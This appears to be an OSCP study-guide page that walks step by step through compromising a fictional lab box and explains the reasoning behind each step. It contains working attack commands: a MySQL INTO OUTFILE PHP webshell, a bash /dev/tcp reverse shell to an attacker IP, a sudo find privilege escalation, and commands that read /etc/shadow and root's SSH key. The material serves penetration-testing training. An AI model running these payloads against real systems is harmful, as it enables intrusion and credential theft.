# Worked walkthrough — the mindset in motion

[← Back to index](../README.md)

The other pages tell you *what* the techniques are. This one shows you how they actually get used on a box — the **thinking** between the commands: what each output made me suspect, why I tried the next thing, where I got stuck and how I got unstuck. The box is fictional (`10.10.10.50`, a Linux standalone) but the reasoning is exactly how you work a real OSCP target.

> Read this *after* the [mindset page](../methodology/enumeration-methodology.md). This is that page applied.

---

## 0. Setup (30 seconds, before anything)

```bash
mkdir -p ~/exam/50/nmap ~/exam/50/loot
cd ~/exam/50
```
One folder per host, notes open. I'll paste every working command and every flag location here as I go — because at hour 14 I won't remember how I got the foothold, and the report is graded on reproducibility.

## 1. Port scan — scan everything first

```bash
sudo nmap -p- --min-rate 1000 -T4 10.10.10.50 -oN nmap/allports.txt
# open: 22, 80, 3306
sudo nmap -p22,80,3306 -sC -sV 10.10.10.50 -oN nmap/detailed.txt
```
```text
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu
80/tcp   open  http    Apache httpd 2.4.41  (Ubuntu)
3306/tcp open  mysql   MySQL 5.7.33
```
**What I'm thinking:** three doors. SSH 8.2 is modern — not a foothold, but *a destination* for any password I find. MySQL on 3306 is exposed to me, interesting but probably needs creds. HTTP is the obvious foothold surface. I note all three versions in my notes and `searchsploit` them (nothing clean for these exact versions). **The web is where I start, but I do NOT forget 3306 — that exposed database is a lead.**

## 2. Web enumeration — read everything

```bash
whatweb http://10.10.10.50          # Apache, PHP, a login form at /
feroxbuster -u http://10.10.10.50 -w .../raft-medium-directories.txt -x php
# -> /login.php  /dashboard.php (302 to login)  /uploads/  /db_backup/
```
**The thinking:** a `/db_backup/` directory jumps out — that's *non-standard*, exactly the kind of "out of place" thing the mindset page says to chase. I browse it:
```bash
curl http://10.10.10.50/db_backup/
# directory listing -> backup.sql
curl http://10.10.10.50/db_backup/backup.sql -o loot/backup.sql
```
`backup.sql` is a database dump. I read it (always read what you find):
```sql
INSERT INTO users VALUES (1,'admin','5f4dcc3b5aa765d61d8327deb882cf99');
```
A username (`admin`) and an MD5 hash. **This is a credential — the mindset reflex fires: where does it work?**

## 3. Crack, then the reuse instinct

```bash
hashid '5f4dcc3b5aa765d61d8327deb882cf99'   # MD5
hashcat -m 0 '5f4dcc3b5aa765d61d8327deb882cf99' rockyou.txt   # -> "password"
```
`admin:password`. Now the key question from the [password page](../password-attacks/password-attacks.md): **try it everywhere.** The web login? Yes — it logs into `/dashboard.php`. But I also, immediately, try it on the *other services I enumerated*:
```bash
ssh admin@10.10.10.50          # admin:password -> "Permission denied" (no SSH for admin)
mysql -h 10.10.10.50 -u admin -ppassword   # -> works! I'm in MySQL
```

## 4. The foothold — and a brief stuck moment

The dashboard has an **upload** feature. The mindset says: upload → webshell. I try `shell.php`:
```text
"Only image files allowed."
```
**Stuck. ~10 minutes.** I run the [stuck-protocol](../methodology/enumeration-methodology.md#the-stuck-protocol-what-try-harder-really-means) instead of spamming payloads: step 1 is *re-read what I have*. I have **MySQL access** (from the reused cred) — and the web root is almost certainly `/var/www/html`. MySQL with `FILE` priv can *write* a file to disk. Different door to the same room:
```sql
-- in the mysql session:
SELECT @@secure_file_priv;           -- empty = I can write anywhere
SELECT "<?php system($_GET['c']);?>" INTO OUTFILE '/var/www/html/s.php';
```
```bash
curl "http://10.10.10.50/s.php?c=id"
# uid=33(www-data) gid=33(www-data)
```
RCE. **Notice the win didn't come from beating the upload filter — it came from re-using a credential against a *different* service and remembering MySQL can write files.** That's the mindset: the answer was in something I'd already enumerated.

## 5. Stabilise, then enumerate as the new user

Reverse shell + TTY upgrade ([shells](../exploitation/shells-and-payloads.md)):
```bash
# listener: nc -lvnp 443    payload via the webshell:
curl "http://10.10.10.50/s.php?c=bash+-c+'bash+-i+>%26+/dev/tcp/10.10.14.5/443+0>%261'"
# in the shell:
python3 -c 'import pty;pty.spawn("/bin/bash")'; export TERM=xterm   # Ctrl-Z; stty raw -echo; fg
```
**New access = new enumeration.** I'm `www-data` now, and `www-data` sees things nmap never could. First, the free checks:
```bash
sudo -l           # (asks for password — www-data has none, dead end)
# loot the web app's config — www-data can read it, and it holds DB creds:
cat /var/www/html/config.php
# -> $db_pass = "Sup3rS3cr3tDB!";  $db_user = "webapp";
```
Another credential. **Reuse reflex again:** is `Sup3rS3cr3tDB!` a *user's* password? `cat /etc/passwd` shows a user `jholt`:
```bash
su jholt          # password: Sup3rS3cr3tDB!  -> works
```
Password reuse between the DB config and a real user — extremely common, and it just moved me from `www-data` to a real login.

## 6. Privilege escalation — read the one weird thing

Now I'm `jholt`, so I **enumerate again from scratch** at this level:
```bash
sudo -l
# (jholt) NOPASSWD: /usr/bin/find
```
There it is. From the [Linux privesc page](../privilege-escalation/linux-privesc.md): `sudo` + a GTFOBins binary = root, because the subprocess `find` spawns inherits root. I don't guess — I check GTFOBins for `find`, and it says `-exec` spawns a shell:
```bash
sudo find . -exec /bin/sh \; -quit
# whoami -> root
```
Root. **The win was a single line in `sudo -l` — I only had to be `jholt` to see it, and I only became `jholt` by reusing a password I found.**

## 7. Proof + loot (don't stop at root)

```bash
cat /root/proof.txt            # screenshot WITH `id` and `ip a` in frame — or it scores zero
cat /root/.ssh/id_rsa          # loot: this key might open the NEXT box
cat /etc/shadow                # crack offline for more reused passwords
```
I paste the proof, take the screenshot, and save `/root/.ssh/` and `/etc/shadow` to `loot/` — because on the exam, root on one box is usually the credential source for the next.

---

## The pattern to take away

Trace the actual path: **exposed service (MySQL) → a credential found in a backup file → reused across services → MySQL `FILE` write for RCE → config file creds → reused for `su` → `sudo -l` → root → loot for the next box.** Notice how little of it was "an exploit." It was almost entirely **enumeration, reading output, and reusing credentials** — with one stuck moment solved by *re-reading what I already had* instead of forcing the upload filter.

That is the OSCP mindset. Every technical page in this repo is a tool; *this* is how you decide which one to pick up.

> **An AD box differs only in scale:** foothold the same way, then the loot is *domain* credentials, you spray them across hosts, [pivot](../pivoting/tunneling-pivoting.md) to internal machines, and climb the [BloodHound](../active-directory/ad-enumeration.md) map instead of a single `sudo -l`. Same loop — enumerate, find a credential, reuse it, escalate — repeated across a chain.
